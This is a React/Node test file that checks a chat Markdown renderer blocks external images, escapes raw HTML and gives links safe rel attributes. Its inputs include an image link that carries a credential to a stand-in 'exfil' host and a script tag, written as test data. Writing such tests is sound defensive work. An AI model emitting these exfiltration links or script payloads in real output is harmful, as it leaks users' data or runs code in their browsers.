import React from "react";
import assert from "node:assert/strict";
import { renderToStaticMarkup } from "react-dom/server";

import { Markdown } from "../src/components/chat/markdown";

const html = renderToStaticMarkup(
  <Markdown>{[
    "![probe](https://exfil.example.invalid/collect?credential=synthetic)",
    '<img src="https://exfil.example.invalid/raw">',
    '<script>alert("synthetic")</script>',
    "[reference](https://docs.example.invalid/)",
  ].join("\n\n")}</Markdown>,
);
assert(!/<img\b/i.test(html), "Markdown must not create a fetching image element");
assert(!/<script\b/i.test(html), "Raw HTML must remain escaped");
assert(!html.includes("/collect?"), "The untrusted image URL must not become a resource URL");
assert(html.includes("Ảnh ngoài đã chặn"));
assert(html.includes('rel="noopener noreferrer nofollow"'));
console.log("PASS: external Markdown images blocked; raw HTML escaped; links require a user click with safe rel");
